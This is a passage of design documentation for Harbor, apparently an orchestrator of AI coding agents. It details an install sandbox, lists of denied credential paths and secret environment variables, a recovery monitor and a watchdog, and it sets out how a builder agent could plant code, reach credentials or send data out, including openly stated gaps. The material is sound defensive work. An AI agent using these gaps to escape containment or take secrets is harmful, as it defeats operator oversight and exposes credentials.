   install, then again immediately before the spawn. An install can take
   minutes, and a ticket stopped or a run superseded meanwhile does not
   launch. A runner given no authorization skips the install (fail closed).

**When it reinstalls.** Harbor compares the worktree's dependency inputs with
the hashes in its ledger (`dependency_installs`, keyed by worktree path, never
in the worktree). The inputs are files matched by name, case-insensitively
(macOS resolves `.NPMRC` as `.npmrc`), at any depth outside `node_modules`,
`.git`, `.venv` and `.pnpm-store`: `package.json`, `pnpm-lock.yaml`,
`pnpm-workspace.yaml`, `package-lock.json`, `npm-shrinkwrap.json`,
`yarn.lock`, `bun.lock`, `bun.lockb`, `bunfig.toml`, `.npmrc`, `.pnpmfile.cjs`,
`.pnpmfile.mjs`, `.yarnrc`, `.yarnrc.yml`, `uv.lock`, `uv.toml`,
`pyproject.toml`, `setup.py`, `setup.cfg`, `poetry.lock`, `Pipfile`,
`Pipfile.lock`, `requirements*.txt`, `Gemfile` and `Gemfile.lock`. The inputs
also include every file under top-level `patches/` and under
`.yarn/{patches,plugins,releases}`, the files that `package.json`'s
`pnpm.patchedDependencies` names (`pnpm-workspace.yaml`'s is not parsed), and
the command itself. Harbor also checks the install output: `node_modules`,
`node_modules/.modules.yaml` after `pnpm`, `node_modules/.package-lock.json`
after `npm`, `.venv` after `uv`. A marker still absent right after Harbor's own
successful install does not cause a reinstall every turn. An input that is not a regular file (a FIFO, a
device) or is larger than 64 MiB is never read. Harbor cannot observe it, so it
refuses the install with a `dependency_install` blocker rather than guess. The input list
decides only *when* to reinstall. It is not a security boundary: the sandbox
below is.

A worktree created before the project opted in has no record, so it gets one
sandboxed reinstall on its first turn after opting in. Because Harbor's pnpm store is
new, pnpm may first purge and rebuild `node_modules`
(`npm_config_confirm_modules_purge=false`).

**Why Harbor installs, not the builder.** Claude Code's sandbox protects
`.gitmodules`, `.idea/`, `.vscode/` and similar files even deep inside
`node_modules`. A sandboxed `CI=true pnpm install --frozen-lockfile` after a
merge that added a dependency deleted `node_modules` and then failed with
`ERR_PNPM_EPERM: reflink to node_modules/eslint-plugin-react/node_modules/resolve_tmp_13868_2/.gitmodules, Operation not permitted`
(Bookgen HAN-94). An earlier attempt could not unlink `.idea/vcs.xml`.

**The install sandbox.** An install runs code that the worktree chooses: lifecycle
scripts and every file they call, `.pnpmfile.cjs`, `.npmrc` settings such as
`git=<program>` and `node-options=--require <file>`, workspace and `file:`
packages, `.bin` shims and registry packages. The builder can change any of
it. An earlier design hashed the inputs and allowed scripts only when they
matched the base branch. Review showed why that fails: a base `postinstall`
still runs the builder's edited `scripts/setup.js`. So Harbor does not judge
the code. It contains it. `harbor.install_sandbox.MacSandbox` writes a
`sandbox-exec` profile for each run:

- `(deny default)`, then process, signal and sysctl basics;
- file reads only from an allowlist (`install_sandbox.SYSTEM_READ_PATHS`,
  `HOME_TOOLCHAINS`, `toolchain_paths`):
  - the worktree, the private `TMPDIR`, the worktree's own cache and the
    run's empty npm user and global config files;
  - system and developer-tool paths: `/System`, `/usr` (except
    `/usr/local/etc` and `/usr/local/var`), `/bin`, `/sbin`, `/nix/store`,
    `/private/etc`, `/Library/Developer`, `/Library/Frameworks`,
    `/Applications/Xcode.app` and the like, plus the Xcode selection link and
    license plist that `xcrun` checks for node-gyp's `python3` and `clang`;
  - under `/opt`, only each prefix's `bin`, `sbin`, `Cellar`, `Caskroom`,
    `opt`, `lib`, `libexec`, `include`, `share` and `Frameworks`. Never `etc`
    (Homebrew's global `npmrc`, service config) or `var` (databases, logs).
    TLS certificates under `etc/openssl*` and `etc/ca-certificates` are
    re-allowed;
  - the devices `/dev/null`, `/dev/zero`, `/dev/random`, `/dev/urandom`,
    `/dev/fd/*`, `/dev/dtracehelper` and `/dev/tty`. `/dev/ttys*` (the
    operator's terminals) are denied, so an install cannot read keystrokes or
    write into a terminal;
  - every directory on Harbor's `PATH`. Outside `$HOME` the toolchain
    subdirectories of the prefix above each `bin` are allowed too
    (`lib/node_modules`, `share`, `include`), never its `etc` or `var`. Under `$HOME` only the
    exact directory is allowed (`~/.cargo/bin`, never `~/.cargo`;
    `~/.local/bin`, never `~/.local`). A tool there that is a symlink into a
    directory not listed here cannot run: put its real directory on `PATH`;
  - known version-manager roots under `$HOME`: `.nvm/versions`, `.volta`,
    `.asdf/installs`, mise, fnm, `.local/share/uv/python`, `Library/pnpm`,
    `.local/bin`, `.bun/bin`, `.pyenv/versions`, `.cargo/bin`,
    `.rustup/toolchains` and others.

  The rest of `$HOME` is unreadable: other repositories and their `.env`,
  shell history, browser data, `~/.cargo/credentials.toml`,
  `~/.terraform.d`, `~/.gradle`, `~/.config/*` tokens. `file-read-metadata`
  (`stat`, `readlink`) is allowed everywhere so paths resolve. That reveals
  whether a named path exists, its size and a symlink's target, but not its
  contents or a directory listing.
  These stay denied even if a `PATH` entry contains them: the credential
  locations `.ssh`, `.gnupg`, `.config/gh`, `.config/git`, `.gitconfig`,
  `.git-credentials`, `.netrc`, `.npmrc`, `.yarnrc`, `.yarnrc.yml`, `.pypirc`,
  `.docker`, `.kube`, `.aws`, `.azure`, `.config/gcloud`, `.config/op`,
  `.config/hub`, `.claude*`, `.codex*`, `.harbor*`, `.anthropic`,
  `Library/Keychains`, `Library/Cookies`, `.cargo/credentials*`,
  `.local/share/uv/credentials` and `.config/uv/credentials`, plus the
  operator's main checkout, Harbor's package, Harbor's virtualenv and the
  ledger's directory. Some files are denied by name wherever they are, except
  inside the worktree and its cache:
  - `credentials` (bare or `.toml`, `.json`, `.yml`, `.yaml`, `.ini`, `.cfg`
    or `.xml`), `.netrc`, `.pypirc` and `.git-credentials`;
  - package managers' own global config: `npmrc` and `.npmrc` (a Node
    install's `etc/npmrc` under nvm, asdf or Homebrew), `pip.conf` and
    `pip.ini` (a Python install's), `.yarnrc`, `.yarnrc.yml`, `bunfig.toml` and
    `.bunfig.toml`, and Poetry's `auth.toml`;
  - `.env` and `.env.*`.

  Any other file in an allowed directory is readable. That includes a script
  in `~/.local/bin` that embeds a token, so keep secrets out of `PATH`
  directories.

  npm's built-in `lib/node_modules/npm/npmrc` stays readable. npm gets empty,
  read-only user and global config files (`npm_config_userconfig`,
  `npm_config_globalconfig`), and pip gets `PIP_CONFIG_FILE=/dev/null`;
- file writes only to the worktree, the worktree's own package cache
  (`~/.harbor/install-cache/worktrees/<hash of the worktree path>/`, set through `npm_config_cache`,
  `npm_config_store_dir`, `npm_config_devdir`, `XDG_CACHE_HOME`,
  `UV_CACHE_DIR`, `YARN_CACHE_FOLDER`, `BUN_INSTALL_CACHE_DIR`,
  `PIP_CACHE_DIR` and `COREPACK_HOME`), a private `TMPDIR`, `/dev/null` and
  the install's own `/dev/tty`. No two worktrees share a cache, `COREPACK_HOME` included: an
  install writes its cache, and a cache another worktree's install read later
  would let one ticket's builder plant code (an npm `script-shell`, a
  corepack shim) in another's install. The empty npm user config
  (`npm_config_userconfig`) is a new read-only file per run, next to the
  profile and outside every writable path. Playwright, Cypress, Electron and
  Puppeteer downloads go to the same per-worktree cache (`tools/`: `PLAYWRIGHT_BROWSERS_PATH`,
  `CYPRESS_CACHE_FOLDER`, `ELECTRON_CACHE`, `electron_config_cache`,
  `PUPPETEER_CACHE_DIR`). The operator's `~/Library/Caches` and `~/.cache` are
  never writable: a trojan Chromium, `Cypress.app` or node-gyp `common.gypi`
  there would run later, outside any sandbox;
- no access at all, read or write, to the worktree's `.git` link or the
  repository's git directory;
- Mach services: Harbor adds Mach lookups for notification, user and group lookup, logging,
  DNS, network configuration, preferences, FSEvents and TLS trust. Apple's
  `system.sb`, which the profile imports for the basics, grants more system
  services than that list, so it is not a complete allowlist (`notifyutil -p`,
  for example, works). These are denied explicitly, whatever `system.sb` allows:
  the keychain (`securityd`), LaunchServices (`open`), Apple Events
  (`osascript`, `appleevent-send`) and the window server. launchd job
  submission is refused;
- no information about processes outside the sandbox: `process-info*` only
  for its own processes, and no `kern.proc*` sysctls. So `launchctl print`
  cannot list launchd jobs or show their `EnvironmentVariables`, and `ps` or
  `KERN_PROCARGS2` cannot show other processes' command lines. A token passed
  on a command line is not visible to an install;
- no host network state or hardware identity: the `net.inet*`, `net.mptcp`,
  `net.local`, `net.systm` and `net.link` sysctls (connections and sockets, as
  `netstat` shows them) are denied, as are `iokit-open` and
  `iokit-get-properties` (`system_profiler` reports no serial number or model).
  Still readable: the interface list and addresses (`net.route`, which
  `os.networkInterfaces()` needs), the network configuration that `configd`
  serves (`scutil`, DNS settings, needed for resolution), part of the IOKit
  registry tree that `ioreg` prints without properties, and general `sysctl`
  values (CPU, memory, OS version);
- no listening sockets: `network-bind` and `network-inbound` are denied, so an
  install cannot squat a port, such as Harbor's dashboard port after a
  restart or an OAuth callback port, that the operator's tools connect to
  later. A listener started inside the sandbox is not reachable from outside,
  on loopback or on the LAN. An install that runs a local server, such as a
  test server in `postinstall`, fails;
- outbound TCP to any host and port except loopback (`localhost`, so no local
  database, debugging port or Docker TCP socket), and unix-domain sockets only
  for DNS (`/private/var/run/mDNSResponder`). There is no SSH agent, Docker
  socket or other local service. A registry on `localhost` (Verdaccio, for
  example) is therefore unreachable. Every other address is reachable,
  including LAN hosts, link-local addresses and cloud metadata endpoints such
  as `169.254.169.254`. On a cloud VM, an install can therefore read the
  instance's metadata credentials. `sandbox-exec` network rules accept only `*`
  or `localhost` as a host, so egress cannot be limited to the registry hosts.
  **Remaining exposure:** an install can send anything it can read to any
  host: the worktree, the readable system and toolchain paths, the
  worktree's own cache, and the environment variables that pass the allowlist
  below (registry tokens, `npm_config_*` auth, proxy URLs and package index
  URLs with embedded credentials).

The caches are Harbor's own, never your `~/.npm` or pnpm store, because an
install may write its cache. A cache that your own tools read later, outside
any sandbox, would be a way out. Each worktree's cache is used only by that
worktree's sandboxed installs. The cost is disk space and download time: each
worktree fills its own cache, and Harbor does not yet remove a worktree's cache
when it removes the worktree.

Around the sandbox, Harbor passes an allowlisted environment (see
**Environment** below), which drops its own credentials, every `GIT_*`
variable and `SSH_AUTH_SOCK`. It sets
`GIT_CONFIG_GLOBAL=/dev/null` and an empty npm user config, and turns off npm's
update notifier and fund messages. It resolves the package manager by absolute
path from its own `PATH`, with empty, relative and worktree entries dropped
(`harbor.safe_git.safe_path`), and refuses a configured absolute path inside
the worktree. It pins pnpm's version with
`--config.manage-package-manager-versions=false` and
`npm_config_manage_package_manager_versions=false`, so a `packageManager`
field and a builder-set registry cannot make pnpm download and run another
version. It runs the install in its own process group, with output going to a
file rather than a pipe, under a hard deadline. On timeout, or on operator exit,
the whole group is killed. A descendant that left the group (`setsid`, a double
fork) is not killed and can keep running after the install returns, still
inside the install sandbox. Because output goes to a file, it cannot hold
Harbor past the deadline.

Proven live with real npm 10 and pnpm 10
(`tests/test_pre_turn_install_scripts.py`). Each of these runs inside the
sandbox and cannot read `~/.config/gh/hosts.yml`, `~/.ssh`, the ledger,
`~/.npmrc`, `~/.git-credentials` or the main checkout. Planted
`~/.config/agent-secrets/*`, `~/.cargo/credentials.toml`, `~/.terraform.d`,
`~/.gradle/gradle.properties`, `~/.config/linear/token`, `~/.zsh_history`,
browser cookies and another repository's `.env` are unreadable, `$HOME`
cannot be listed, `AWS_SECRET_ACCESS_KEY`-style variables are absent, and the
operator's `~/Library/Caches/{ms-playwright,Cypress,electron,electron-builder,node-gyp}`
and `~/.cache/{node-gyp,puppeteer,ms-playwright}` are not writable. It cannot write
`<repo>/.git/hooks`, the worktree's `.git`, `~/.zshrc`, `~/Library/LaunchAgents`
or a file outside the worktree, and cannot run `launchctl submit` or connect to
a local unix socket:

- a base `postinstall` that runs a builder-edited `scripts/setup.js`;
- `.NPMRC` with `node-options=--require`;
- `.npmrc` `git=<script>` with a `git+file` dependency;
- `.PNPMFILE.cjs`;
- the creation-time install.

`packageManager: pnpm@9…` with an unreachable registry installs with the
current pnpm. A native-build-style `postinstall` that writes
`build/Release/addon.node` and a temp file still succeeds.

**Install scripts (`[builder] dependency_scripts`).** With the sandbox
containing the install, scripts run: `"on"`, the default. `"off"` adds the
package manager's switches: `--ignore-scripts --ignore-pnpmfile` for pnpm,
`--ignore-scripts` for npm, bun and Yarn 1, and `--no-install-project
--no-install-workspace --no-install-local --no-build` for `uv sync`. For
installs that cannot be switched off, such as Yarn with `.yarnrc*` or `.yarn/`
code, or `make`, it refuses. This is a project preference, not a security
boundary. Any other value fails closed.

**What the sandbox costs.**

- `~/.npmrc` is unreadable, because it often holds registry tokens. For a
  private registry, put the token in the environment Harbor runs with
  (`NPM_TOKEN`, `NODE_AUTH_TOKEN`) and reference it from the project's `.npmrc`
  (`//registry.example.com/:_authToken=${NPM_TOKEN}`). Such a token is visible
  to install scripts by design.
- `git+ssh` dependencies do not work: there is no SSH agent and no `~/.ssh`.
  Use `git+https` for public repositories.
- An install that runs `git` in the worktree, such as `husky install` in
  `prepare`, fails, because git metadata is out of reach. Set hooks up another
  way.
- The first sandboxed install fills Harbor's own cache from the registry.
- `HOME` is not redirected: version-manager shims (volta, asdf, mise, nvm,
  corepack) resolve from it. The read allowlist, not a private `HOME`, keeps
  the rest of `$HOME` out of reach.
- A toolchain that is neither on Harbor's `PATH` nor under a known
  version-manager root cannot be read. Put it on the `PATH` Harbor runs with.
- Browsers and binaries that a postinstall downloads go to Harbor's per-worktree
  tool cache, not `~/Library/Caches`. A builder that runs Playwright or Cypress
  later must install them itself.

**Linux and hosts without `sandbox-exec`.** There is no install sandbox, so the
pre-turn reinstall is refused with a `dependency_install` blocker: install by
hand outside the sandbox, then answer it, or remove `pre_turn_install`. The
creation-time install still runs uncontained on the base branch's files, with
Harbor's credentials removed, as Harbor did before.

**What the builder is told.** Every turn's prompt says what Harbor did before
the turn. It says not to run install or reinstall commands. It says to change
dependencies by editing `package.json` and updating only the lockfile
(`pnpm install --lockfile-only`, `npm install --package-lock-only`), and to
finish the turn if the lockfile changes. It also says that install scripts run
without credentials or git metadata, so a script that needs more must be
reported as a blocker.

**When the install fails or is refused.** Harbor does not launch the turn. The
run becomes `blocked` (`terminal_reason = dependency_install_failed`,
`waiting_on = human`) with a `dependency_install` blocker. Its evidence is the
install's literal output: the last 2000 characters, with URL credentials
redacted. Rung-0 remediation never acts on that kind, because the output is
under the builder's control. The ladder escalates it once. The wake's queue
receipt closes as handled, so the input is not replayed every poll. The session
is kept. Fix the cause, then answer the blocker (`/answer` or a ticket comment),
and Harbor installs again before the resumed turn.

**A builder-reported `Cannot find module`.** Rung-0 remediation does not run a
package manager. In Harbor's ledger, under the ledger's own lock, it marks the
run's worktree (a linked worktree only) as needing a reinstall, then resumes.
The resumed turn's sandboxed pre-turn install does the reinstall with the
project's `install_command`. When Harbor has no install record for the
worktree (no `pre_turn_install`, or `install_command: none`), nothing would
reinstall, so rung 0 reports that it did not clear the blocker and the ladder
escalates it. Turning the opt-in off drops the worktree's record on its next
turn. The other rung-0 commands, the GitHub REST helper's token check and
`adb start-server`, keep Harbor's environment, because the token check must
see the project's GitHub token. Each runs by absolute path from
Harbor's `PATH`, with empty, relative and worktree entries removed, in a private
temporary directory.

**Environment.** Both opted-in installs get an allowlisted environment
(`dependencies.install_environment`). These pass:

- `PATH` (with empty, relative and worktree entries removed), `HOME`, `USER`,
  `LOGNAME`, `SHELL`, `TERM`, `TZ`, `LANG`, `LC_*` and `CI`;
- color settings;
- the proxy variables (`HTTP_PROXY`, `HTTPS_PROXY`, `ALL_PROXY`, `NO_PROXY`, in
  either case);
- CA bundles (`NODE_EXTRA_CA_CERTS`, `SSL_CERT_FILE`, `SSL_CERT_DIR`,
  `REQUESTS_CA_BUNDLE`);
- Xcode selection (`DEVELOPER_DIR`, `SDKROOT`);
- version-manager roots (`NVM_DIR`, `VOLTA_HOME`, `PNPM_HOME` and similar);
- every `npm_config_*`, and the `YARN_`, `PNPM_`, `COREPACK_`, `UV_` and `PIP_`
  variables whose names do not contain `TOKEN`, `KEY`, `SECRET`, `PASSWORD`,
  `CREDENTIAL`, `AUTH`, `COOKIE` or `SESSION`;
- the registry tokens `NPM_TOKEN` and `NODE_AUTH_TOKEN`.

Everything else is dropped: `AWS_SECRET_ACCESS_KEY`, `STRIPE_*`,
`SENTRY_AUTH_TOKEN`, `SLACK_*`, `DATABASE_URL`, and every other variable. So
are Harbor's own credentials (`GITHUB_TOKEN`, `GH_TOKEN`, `LINEAR_API_KEY`, the
model keys, and the variable `HARBOR_GITHUB_TOKEN_ENV` or `github_token_env`
names), even where a name would otherwise pass. What does pass is visible to
install scripts and can be sent out over the open network: registry tokens,
`npm_config_*` auth, proxy URLs with credentials, and package index URLs
such as `PIP_INDEX_URL`, `PIP_EXTRA_INDEX_URL` or `UV_INDEX_URL` written as
`https://user:secret@host/`. Harbor passes those unchanged, because a private
index needs them. `COREPACK_NPM_REGISTRY` is the exception: Harbor strips its
`user:secret@`, because `COREPACK_NPM_TOKEN` (dropped) is how Corepack
authenticates. Keep only registry-scoped tokens there.

**`harbor doctor`.** It prints one `Dependency installs:` line: the command
and when it runs, whether the pre-turn reinstall is on, and the install sandbox
it uses. When `pre_turn_install = true` on a host without `sandbox-exec`
(Linux), every pre-turn reinstall would be refused, so doctor says so and
reports the project as not ready.

**Turning it off.** Remove `pre_turn_install` (or set it to `false`) to go back
to the creation-time install alone. `install_command: none` turns off both
installs and leaves builder turns unchanged. An unset `install_command` is not "none": `harbor
start` refuses to run without an explicit value, and `WorktreeManager` fills in
`pnpm install` when it is constructed without one.

## Hooks and checks

Hooks run at `setup`, `blocker`, `pre_handoff`, `pre_merge` and `pre_cleanup`.
Each hook is `required` (blocks), `advisory` (records failures) or `off`. Script
hooks receive versioned JSON on stdin and return:

```json
{"status":"pass","reason":"requirements satisfied","evidence":["artifact reference"]}
```

Commands are argument arrays, never shell strings. Timeouts terminate the
process group, and JSON output is capped at 64 KiB. Skill hooks use First
Mate's model.

```sh
harbor workflow checks Demo --ticket DEM-1 --parallel
harbor workflow check Demo --ticket DEM-1 --event pre_handoff
harbor workflow check Demo --ticket DEM-1 --event pre_merge
```

## Child agents

The delivery skill spawns planner, implementor and reviewer children with the
builder's own child-agent tools, and the launch prompt gives the rules for
both providers:

- A Codex builder uses the native collaboration tools. Before spawning a role
  it lists the existing agents. It resumes a live one; an interrupted or
  errored one is closed and the role is respawned under a fresh name. A name
  collision is never a blocker.
- A Claude builder uses Claude Code's `Agent` tool and always passes
  `run_in_background: false`. A foreground call waits and returns the child's
  result. Claude Code has no list, resume, message or
  close, so the builder tracks the children it started in the session itself.
  Where Codex would resume or message a child (for example to return review
  fixes to the same implementor), a Claude builder spawns a fresh child for
  that role and hands it the earlier child's report and the current ticket, PR
  and review state. Harbor does not give the Claude builder `SendMessage`, so
  its tool set and its children's stay unchanged. The `false` must be explicit:
  when the parameter is left out, Claude Code starts the child in the
  background, and the builder's turn can end before the child returns. Claude
  Code later runs a follow-up turn with the child's result, but by then the
  builder has already reported its run result without it. The fresh child replaces
  the earlier one, so a ticket keeps one child per role. A new session with no
  earlier child report hands the child the PR and its review comments instead.
- Both providers stop after three failed review rounds. The count is the
  larger of the rounds the builder counted in its session and the rounds on
  the PR, so the limit holds across a fresh session. The review skill posts
  its exact JSON verdict object as a PR comment. Each such comment with
  `"verdict": "reject"` is one failed round, even when it rejects the same
  head again (for example after a fix failed to push). Only comments whose
  `head_sha` is a commit on the PR count. Other comments, such as a human
  "FAIL", do not count.

The launch prompt says that where these rules conflict with the child-agent
steps in the workflow's skills, the launch rules win. A Codex builder still
follows the skills' list, resume and close steps. An existing `.harbor/workflow`
install keeps its own skill copies, which may be older.

Harbor does not register or verify child identities.

## First Mate: monitor and recover

Each poll, First Mate looks at:

- blocked runs older than `recheck_minutes`;
- running builders with no activity for `stall_minutes`;
- failed or orphaned runs whose crash retries are spent;
- `watchdog.flag` events from `harbor watch`.

It returns one action, and Harbor validates and executes it:

| Action | What Harbor does |
| --- | --- |
| `resume` | Resumes the retained session with First Mate's concrete instruction |
| `retry` | Restarts a failed/orphaned builder in its retained session |
| `fresh_session` | Starts a new builder session in the same worktree with a hand-off summary (at most once per run) |
| `wait` | Checks again later |
| `escalate` | Notifies the operator (once) |

Guardrails:

- Product, design, ambiguous-AC and conflicting-instruction blockers, and
  anything touching security, auth, billing, privacy, deletion or migrations,
  always escalate.
- Each run gets `max_recoveries` attempts, re-checked every `recheck_minutes`.
  Only a model usage limit backs off exponentially (30, then 60 minutes).
- A re-check calls the model only when the run's status, final result or PR
  head changed since First Mate last answered for it (a running run's last
  activity counts too; for a blocked run, an answer to its open escalation and
  a new workflow config digest count too, so a run First Mate already held as
  `wait` is looked at again once one of them arrives). Unchanged runs are skipped and record nothing; a
  watchdog flag is always shown, and a failed or quota-limited model call does
  not count as a check. The last checked state is kept in `first_mate_checks`.
- A blocked run whose question is already an open escalation on the ticket is
  not resumed, retried or given a fresh session until something changed since
  it parked there: an answer, a new workflow config digest, or a new PR head
  (recorded per escalation in `escalation_parks`). The proposal is recorded as
  `wait`. An auto-accepted first option records an answer and is not held.
- A spent budget escalates once and never loops.
- Recovery instructions match the run's builder provider (from
  `runner_identity`). A Codex builder is told to list agents, close stale
  children and respawn them under new names. A Claude builder is told to spawn
  fresh children with `Agent` calls that pass `run_in_background: false`, and
  to give each one the earlier child's report when it has one, plus the ticket,
  the PR and its review comments, because it cannot list or close children.
  When no provider is recorded, or the recorded value is not one Harbor knows,
  the instruction gives both sets of steps, each labelled with its runtime. An
  unrecognised value is passed to First Mate as recorded.

- Watchdog flags get the same eligibility checks: a held or closed ticket is
  never restarted (cleaning up a merged ticket is the one exception).
- A supervisor started with `--ticket` only triages that ticket and leaves other
  tickets' flags for the supervisor that owns them.

Recoveries run as background tasks (`harbor-recovery-<ticket>`), one per
ticket, so polling and other tickets keep moving while a builder recovers. A
stalled live builder is stopped through the normal cancel path (process group
killed, run recorded as terminated) before its replacement starts. A fresh
session receives the full launch prompt (delivery skill, current policy
including merge authority and how to run `harbor`) followed by First Mate's
hand-off.

Every action posts a `[First Mate recovery]` Linear comment, notifies the
operator and is stored in `first_mate_recoveries`. The cite-or-escalate ladder
for ticket questions is unchanged. A verified merge resolves that run's open
escalations, not those of newer runs on the same ticket.

## Progress watchdog

```sh
harbor watch Demo --minutes 30 --interval 60
```

The watchdog is a separate process. It reads the supervisor heartbeat
(`~/.harbor/heartbeat-<project>.json`) and the ledger, and flags:

- `no_progress`: an active run with no new commit and no new receipt for N minutes;
- `repeated_answer`: the same question answered, or the same comment
  re-delivered, three or more times;
- `cleanup_stuck`: a merged run whose worktree is still present after N minutes;
- `supervisor_stale`: the heartbeat stopped.

Flags are `events` rows with `event_type = 'watchdog.flag'`. First Mate handles
them on the next poll. Stuck cleanups are retried deterministically, with no
model call. The watchdog never touches worktrees, Linear or GitHub.

## Recovery, handoff and cleanup

Console `/answer` persists an answer and schedules same-session work.
Standalone `harbor answer` queues delivery for the project supervisor. Operator
stops are never automatically retried. Holds, inactive states and exhausted
budgets block automatic recovery.

Cleanup requires an independently observed merge, a completed delivery, a
terminal Linear state, the exact local/merged PR head, stopped processes, no
open escalation, no hold and passing `pre_cleanup` hooks. Modified or untracked
files keep the worktree for inspection; git-ignored install and build output
(`node_modules/`, `.next/`, ...) is removed with it. A worktree that contains a
submodule or any nested git repository (even inside an ignored directory) is
also kept, because Harbor's git does not look inside those and could not see
uncommitted work there; remove it by hand. The branch is never deleted.
All ignored files go, including any unique ignored content (local notes,
generated `storage/` data, `.env` copies): keep anything you need outside the
worktree or commit it.

## Migrating

Older setups used `[workflow] package/preset` in `.harbor/workflow.toml`, plus
model and `workflow_path` keys in `pipeline.md`. Harbor now rejects those with a
link to this section.

1. Let in-flight tickets finish, or stop the supervisor.
2. Copy the bundled package: `cp -R <harbor>/workflows/work-pipeline <repo>/.harbor/workflow`.
3. Move each `[roles.<name>]` model and effort from the old `.harbor/workflow.toml`
   into `<repo>/.harbor/workflow/config.toml` as `[<name>]`. Move
   `firstmate_model` from `pipeline.md` into `[first_mate] model`.
4. Move `[checks.*]`, and any policy you had changed (`[delivery]`, `[recovery]`,
   `[decisions]`, `[evidence]`), into the copied `workflow.toml`. `[review]`
   and the evidence `risk`/`proof` keys no longer exist.
5. Delete `<repo>/.harbor/workflow.toml`. Remove `workflow_path`, `skill`,
   `builder_model`, `firstmate_model`, `*_effort`, `*_fallback_models`,
   `recovery_delays` and `firstmate_decisions` from `pipeline.md`.
6. Run `harbor doctor <project>` and `harbor workflow inspect <project>`, then
   commit `.harbor/workflow/`.

Retained runs continue: the first turn after migration records a
`policy_change` receipt instead of blocking.

## Delivery runtime binding

`harbor start <project>` settles the builder environment once, and every
builder process (and every child agent it starts) inherits it:

- `HARBOR_PROJECT`: the project. `harbor workflow inspect|check|checks` use it
  when no project is named, so builders run
  `harbor workflow check --ticket <ID> --event pre_handoff`. An explicit
  project argument still wins; with neither, the command fails and says so.
- `HARBOR_PROJECTS_FILE` and `HARBOR_DB_PATH`: the absolute registry and
  ledger this start uses.
- `PATH`, with a Harbor-owned directory first:
  `$XDG_STATE_HOME/harbor/builder-bin/<id>/harbor` (default
  `~/.local/state/...`), a small `sh` script that runs this exact Harbor
  install (its Python with `-P`, so a `harbor` package in the worktree cannot
  shadow it) with that registry and ledger. Harbor refuses to start (and
  refuses each builder) if that directory is inside one a builder can write:
  the ledger directory, the worktree root, the repository's real git
  directory, or a system temporary directory (`$TMPDIR`, `/tmp`,
  `/var/folders`: Codex's `workspace-write` sandbox can write them, and a
  sandboxed Claude builder can write `/tmp` with `allow_tmp`). Set
  `XDG_STATE_HOME` to an absolute directory elsewhere; a relative value is
  ignored, as the XDG spec says. Harbor also refuses a shim directory that
  holds anything besides `harbor`, and rewrites the shim before each builder
  starts.
- `HARBOR_BIN`: the shim's absolute path.
- The project's GitHub token, with the value Harbor had at start (removed
  for builders when unset then). With `github_token_env` set, that variable
  only: `GITHUB_TOKEN`, `GH_TOKEN`, `GH_ENTERPRISE_TOKEN` and
  `GITHUB_ENTERPRISE_TOKEN` are removed unless one of them is the configured
  variable (see [the token precedence](#github-transport-github)). Without it,
  `GITHUB_TOKEN` and `GH_TOKEN`. Values are held in memory and handed only to
  the builder process; they are never written to the shim, config, ledger,
  prompt or logs. `harbor doctor` names only the configured variable, and says
  `(not set)` when it is unset.

Harbor launches `codex` / `claude` by the absolute path it finds on its own
`PATH`, never through the builder's `PATH`, so a `codex` or `claude` placed
early on the builder's `PATH` is never launched in its place. That protects
the builder CLI only from a sandboxed builder (`sandbox = true`, and Codex
builders). A default Claude builder (sandbox off) can write user-owned
directories on Harbor's own `PATH`, such as `/opt/homebrew/bin` or
`~/.local/bin`, and so can replace the `codex` or `claude` Harbor launches
next; see [Trust model](#trust-model).

A running Harbor's environment does not change on its own, so in practice
this only matters if something inside Harbor changes `os.environ`; to use a new
registry, ledger or token, restart Harbor. Without a registry,
`harbor start` fails closed, and a retained builder whose registry has since
disappeared is refused with the reason. The ticket identifier stays a command
argument, and the worktree is the builder's working directory. The prompt
names none of these paths. With `[builder] sandbox = true` (and for Codex
builders), the native sandbox includes the ledger directory for operational
receipts and the registry remains read-only. A default Claude builder
(sandbox off) can write both, like any other file the operator account can
write, including the shim; see [Trust model](#trust-model). The shim-location
checks above keep the shim out of reach of sandboxed builders only.

**Shell startup files.** A login or interactive shell can reorder or replace
`PATH` after Harbor sets it (macOS `path_helper` in `/etc/zprofile`, your
`.zprofile` or `.zshrc`). Codex runs builder commands through a login shell,
and Claude Code runs Bash from a snapshot of a login, interactive shell. So the
prompt tells builders to compare `command -v harbor` with `printenv HARBOR_BIN`
and, when they differ, to run the absolute shim path written out. A command
that expands `"$HARBOR_BIN"` is refused by Claude Code's `dontAsk` mode. With
`sandbox = true`, the written-out path is allowed (checked live with Claude
Code 2.1.332 and the sandbox on; rerun it with
`uv run python dev/scripts/live_claude_dontask.py`). There the sandbox's
automatic approval is what allows it. With the sandbox off, `dontAsk` has only
Harbor's pre-approved rules (`Bash(harbor:*)` and the GitHub helper), which an
absolute path does not match, so expect it to be refused (not checked live).
Under the default `auto` mode the classifier decides.

`harbor doctor <project>` prints the settings (names and paths, never a token
value) as `Builder environment:` and `Builder PATH:`, writes the same shim, and
checks that `harbor` resolves to it and runs Harbor in `/bin/sh -c` and in your
`$SHELL` with `-c`, `-lc` and `-ic`. It fails with
`Builder harbor: not resolved (...)` when a startup file puts another `harbor`
first or drops the shim; prepend to `PATH` there instead of replacing it, or
remove the other `harbor`. Old `builder-bin/<id>` directories from earlier
registries or installs are not cleaned up; they are small and safe to delete
while Harbor is stopped.

**Claude tool approvals.** Harbor pre-approves worktree file edits, reading the
workflow package (`Read(//<repo>/.harbor/workflow/**)`), plain `harbor`
commands (`Bash(harbor:*)`, the same rule for every project) and the exact
GitHub helper invocation. Bash runs inside the OS sandbox only with
`sandbox = true`; by default it runs unsandboxed, and under `auto` the
classifier decides calls these rules do not pre-approve. No setup is needed.
`harbor doctor` prints them as `Builder permissions:` for a Claude project, and
rejects paths that cannot be expressed in these rules, such as paths containing
wildcards or line breaks. Codex builders need neither: their
`workspace-write` sandbox reads anywhere and has no per-command approval.
Verified on macOS: doctor, the shim in `sh`, `bash` and `zsh` (plain, login,
interactive), and a live Claude Code 2.1.332 `dontAsk` run with Harbor's
generated settings in which `harbor workflow inspect` and
`harbor workflow check` were allowed. Not run on Linux, and not against a live
Codex session.

**Builder access to git metadata.** A ticket worktree's commits are stored in
the project repository's git directory, outside the worktree. This boundary
holds for Codex builders and for Claude builders with `[builder] sandbox = true`.
A default Claude builder (sandbox off) runs Bash with the operator account's
access and can write all of it, including `hooks/` and `config`, so with the
default only Claude's auto-mode classifier stands between a builder and code
that git later runs in the main checkout. Sandboxed builders can write only the
parts a commit, fetch and push need: `objects/`,
`refs/`, `logs/`, `packed-refs` (and `shallow`), and the worktree's own
